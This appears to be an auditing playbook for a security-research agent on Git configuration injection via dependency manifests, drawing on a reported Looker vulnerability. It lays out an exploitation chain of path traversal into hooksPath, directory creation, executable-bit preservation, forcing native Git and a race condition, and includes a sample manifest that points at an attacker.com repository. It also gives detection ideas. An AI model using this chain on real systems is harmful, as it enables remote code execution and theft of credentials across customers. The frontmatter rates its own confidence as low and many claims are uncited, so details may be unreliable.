---
agent: vuln
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 81
single_source_claims: 34
uncited_claims: 47
confidence: low
from_proposal: 20261119-084925.json
---

# Git Configuration Override via Dependency Metadata and Path Traversal

## When it applies
- Auditing applications that process Git repositories with user-controlled dependency manifests (LookML, Dockerfile, package managers)
- Reviewing Git integrations in multi-tenant platforms where users can specify remote dependencies
- Investigating RCE vulnerabilities in CI/CD, project management, or analytics platforms that clone Git repos
- Hunting for configuration injection bugs where metadata fields are concatenated into config files

## Root cause pattern
Applications parse user-controlled dependency manifests (manifest.lkml, package.json, requirements.txt, etc.) and use fields from those manifests to construct Git configuration or perform Git operations. When dependency names, refs, or URLs are concatenated directly into `.git/config` values (especially `hooksPath`) or used in Git clone operations without sanitization, attackers can:

1. **Inject path traversal sequences** in dependency names to redirect `hooksPath` to attacker-controlled directories
2. **Create prerequisite directories** by manipulating the `ref` field to force Git to create intermediate paths as side effects of clone operations
3. **Force executable bit preservation** via Git tree objects using `git update-index --chmod=+x`, bypassing filesystem permission restrictions
4. **Switch from safe to unsafe Git implementations** (JGit → native Git) via edge-case parameters that bypass hook-ignoring behavior
5. **Win race conditions** between config sanitization and hook execution by spamming manifest save endpoints [9c6a8c48577ab320-vuln]

## Investigation path

### Finding Git config injection vulnerabilities
1. **Identify dependency manifest parsing**: Search for code that processes user-controlled dependency manifests. Look for: manifest.lkml, package.json, Gemfile, requirements.txt, build.gradle, or custom dependency formats. [9c6a8c48577ab320-vuln]
2. **Trace dependency fields into Git operations**: For each manifest field (name, url, ref, version), trace where it flows:
   - Is it concatenated into `.git/config` values?
   - Does it influence Git clone paths or repository structure?
   - Is it used in Git command arguments without escaping? [9c6a8c48577ab320-vuln]
3. **Check hooksPath and other config directives**: Grep for `.git/config` writes, especially `hooksPath`, `core.sshCommand`, `core.editor`, `core.pager`, `diff.external`, `upload-pack`, `receive-pack`. Any user-controlled string in these creates code execution potential. [9c6a8c48577ab320-vuln]
4. **Test path traversal in dependency names**: Craft manifests with dependency names containing `../../`, `./../`, or absolute paths. Check if these sequences are preserved when written to Git config. Example: `remote_dependency: { name: "../../../../../../custom_hooks", url: "...", ref: "..." }` [9c6a8c48577ab320-vuln]
5. **Verify directory creation side effects**: Check if manipulating the `ref` field or other parameters causes Git to create directories. Example: `ref: '../../git_hooks'` might cause `git clone` to create the `git_hooks` directory as a side effect when Git tries to resolve the ref. [9c6a8c48577ab320-vuln]

### Building the exploitation chain
6. **Create malicious Git repository**: Host a Git repo containing hook scripts (pre-commit, pre-push, post-checkout). Use `git update-index --chmod=+x <hook>` to set executable bit in the Git tree object, ensuring it's preserved on clone even without filesystem execute permissions. [9c6a8c48577ab320-vuln]
7. **Force native Git execution**: Many applications use JGit (Java) or libgit2 (C) which ignore hooks. Find parameters or code paths that force native Git (`git` binary) execution:
   - Look for `git_auth_configured=true`, `skip_tests=true`, or similar flags
   - Check project creation, commit, push, pull operations for native Git invocation
   - Review error handling paths that might fall back to native Git [9c6a8c48577ab320-vuln]
8. **Win the race condition**: If the application sanitizes config after manifest save but before commit, spam the manifest save endpoint while triggering a Git operation (commit, push, pull). The goal is to execute the Git operation while the malicious `hooksPath` is still in `.git/config`. [9c6a8c48577ab320-vuln]
9. **Trigger hook execution**: Once the malicious config is in place and native Git is used, trigger any Git operation that runs hooks:
   - Commit (pre-commit, prepare-commit-msg, commit-msg, post-commit)
   - Push (pre-push)
   - Checkout (post-checkout)
   - Merge (pre-merge-commit, post-merge) [9c6a8c48577ab320-vuln]

### Reproducing full RCE
10. **Chain all primitives**: The full chain requires:
    1. Path traversal in dependency name → malicious hooksPath in `.git/config`
    2. Directory creation via `ref` manipulation → traversal target directory exists
    3. Malicious repo clone → executable hook script at hooksPath location
    4. Native Git execution → hooks are honored (JGit ignored)
    5. Race win or direct execution → config persists until hook runs [9c6a8c48577ab320-vuln]
11. **Confirm code execution**: Verify that the hook script executes with the application's privileges. Capture output via exfiltration (HTTP callback, DNS query) or side effects (file creation, network connection). [9c6a8c48577ab320-vuln]

## Variant hypotheses
- **Other dependency manifest formats**: If LookML manifest.lkml is vulnerable, check:
  - npm package.json (dependencies, scripts, Git URLs)
  - pip requirements.txt (Git+https URLs)
  - Ruby Gemfile (git:, github:, ref: fields)
  - Maven pom.xml, Gradle build.gradle (SCM sections)
  - Docker Dockerfile (ADD, COPY from Git URLs)
  - Terraform modules (source = "git::...") [9c6a8c48577ab320-vuln]
- **Other Git config directives**: If hooksPath injection works, test:
  - `core.sshCommand` (arbitrary command on Git operations over SSH)
  - `core.editor` (executes on `git commit --amend`, `git rebase -i`)
  - `core.pager` (executes on `git log`, `git diff`)
  - `diff.external`, `merge.tool` (executes on diff/merge operations)
  - `transfer.fsckObjects = false` + malicious Git objects [9c6a8c48577ab320-vuln]
- **Other platforms with Git integrations**: Search for:
  - CI/CD platforms that clone user repos (GitLab CI, Jenkins, GitHub Actions runners if self-hosted)
  - Project management tools with Git integrations (Jira, Trello, Asana)
  - Data platforms that import from Git (Databricks, Mode Analytics, Metabase)
  - IDEs with remote project support (VS Code Remote, JetBrains Gateway) [9c6a8c48577ab320-vuln]
- **JGit vs native Git discrepancies**: When you find one feature disparity (hooks ignored), audit for others:
  - Submodule handling differences
  - LFS (Large File Storage) support gaps
  - Symbolic link handling
  - Credential helper invocation
  - Config file parsing strictness [9c6a8c48577ab320-vuln]

## Detection ideas
- **Monitor .git/config modifications**: Alert on writes to `.git/config` containing path traversal sequences (`../`) in hooksPath, core.sshCommand, core.editor, or other executable directives. [9c6a8c48577ab320-vuln]
- **Detect hook execution from unusual paths**: Normal hooks live in `.git/hooks/`. Alert on Git processes executing scripts from other directories (especially `/tmp`, `/var/tmp`, user home directories, or paths with `../../`). [9c6a8c48577ab320-vuln]
- **Track Git tree objects with executable bits**: Monitor `git update-index --chmod=+x` operations on non-standard file types (not just .sh, .py, but any files in unusual locations). [9c6a8c48577ab320-vuln]
- **Detect rapid manifest updates followed by Git operations**: Alert on accounts that update dependency manifests multiple times per second (race condition indicator) followed immediately by Git commit/push/pull. [9c6a8c48577ab320-vuln]
- **Monitor process execution from Git hooks**: Alert on child processes spawned by Git hooks that are not typical CI/CD tooling (shells, network tools, download utilities). [9c6a8c48577ab320-vuln]

## Pitfalls
- **JGit vs native Git creates blind spots**: Just because an application uses JGit (which ignores hooks) doesn't mean it's safe. Check for fallback paths, error handling, or edge-case parameters that invoke native Git. [9c6a8c48577ab320-vuln]
- **Directory existence is a precondition**: Path traversal in hooksPath fails if the target directory doesn't exist. Attackers need a directory creation primitive (via `ref` manipulation, file upload, or other features). Don't dismiss path traversal just because the directory doesn't exist by default. [9c6a8c48577ab320-vuln]
- **Race conditions are exploitable even with short windows**: If config sanitization happens milliseconds before Git operations, rapid API calls can still win the race. Async systems and distributed architectures make race windows larger. [9c6a8c48577ab320-vuln]
- **Git tree objects preserve execute bit**: Even if the filesystem doesn't allow setting execute permissions, Git tree objects encode the mode (100755 vs 100644). On clone, Git restores the execute bit from the tree object. This bypasses filesystem-level restrictions. [9c6a8c48577ab320-vuln]
- **Not all Git config directives are equally dangerous**: hooksPath executes code on every Git operation. core.sshCommand executes on SSH operations only. core.editor requires interactive use. Rank them by likelihood of exploitation. [9c6a8c48577ab320-vuln]

## Real-world example: Google Looker LookOut (CVE-2025-???)

### Vulnerability chain
Google Looker parsed LookML `manifest.lkml` files containing `remote_dependency` blocks. The dependency `name` field was concatenated directly into `.git/config` hooksPath without sanitization:

```lkml
remote_dependency: {
  name: "../../../../../../tmp/evil_hooks"
  url: "https://attacker.com/malicious-repo.git"
  ref: "../../tmp"
}
```

This resulted in `.git/config` containing:
```ini
[core]
hooksPath = /path/to/project/../../../../../../tmp/evil_hooks
```

### Exploitation steps
1. **Directory creation**: The `ref: "../../tmp"` caused Git clone to attempt resolving that ref, creating `/tmp/evil_hooks` as a side effect
2. **Malicious repo**: Attacker hosted a Git repo with `pre-commit` hook, set executable via `git update-index --chmod=+x .git/hooks/pre-commit`
3. **Native Git forcing**: Sending `git_auth_configured=true&skip_tests=true` parameters forced Looker to use native Git instead of JGit
4. **Race condition**: Spamming manifest save endpoint while triggering commit prevented Looker from overwriting the malicious config before Git executed
5. **RCE**: Git commit executed the pre-commit hook from `/tmp/evil_hooks`, achieving arbitrary code execution as the Looker service user [9c6a8c48577ab320-vuln]

### Impact
Full RCE on Google-managed Looker instances. Post-exploitation, attackers could access the shared secrets folder, enabling cross-tenant lateral movement by reading other customers' credentials. [9c6a8c48577ab320-vuln]

## Takeaways
- To find Git hook injection vulnerabilities: audit all code paths that write to `.git/config`, especially hooksPath directives. Look for user-controlled strings concatenated into config values without sanitization. Check if JGit vs native Git creates execution gaps. [9c6a8c48577ab320-vuln]
- Path traversal isn't just about reading files—it can redirect execution contexts. When finding traversal in configuration paths (not just file reads), trace whether the traversed location is later used as a trust boundary or execution source. [9c6a8c48577ab320-vuln]
- Git's executable bit (100755) is preserved in tree objects and respected on clone. When analyzing file-upload or repo-clone features, check if attackers can force executable permissions via `git update-index --chmod=+x`, bypassing filesystem-level restrictions. [9c6a8c48577ab320-vuln]
- Race conditions between config write and execution are exploitable even with short windows. If code sanitizes/overwrites dangerous config immediately before use, test whether rapid API calls can win the race. Look for TOCTOU gaps in multi-step operations. [9c6a8c48577ab320-vuln]
- In platforms using both interpreted and native implementations (JGit vs Git, libgit2 vs Git, PyGit2 vs Git), audit which code paths use which. Feature disparity creates blind spots—hooks ignored by JGit become attack surface when native Git is triggered by edge-case parameters. [9c6a8c48577ab320-vuln]
- When auditing dependency manifest parsing, enumerate all fields that influence Git operations: name, url, ref, branch, tag, commit, submodules. Any field concatenated into config or used in command arguments without escaping is a candidate for injection. [9c6a8c48577ab320-vuln]
- Directory creation as a side effect of Git operations is an often-overlooked primitive. Check if malformed refs, branches, or submodule paths cause Git to create directories that later serve as traversal targets. [9c6a8c48577ab320-vuln]

## Sources
- 9c6a8c48577ab320-vuln: https://www.tenable.com/blog/google-looker-vulnerabilities-rce-internal-access-lookout (Google Looker LookOut: RCE via Git hooksPath override in LookML manifest dependency names, path traversal + directory creation via ref + executable bit preservation + native Git forcing + race condition)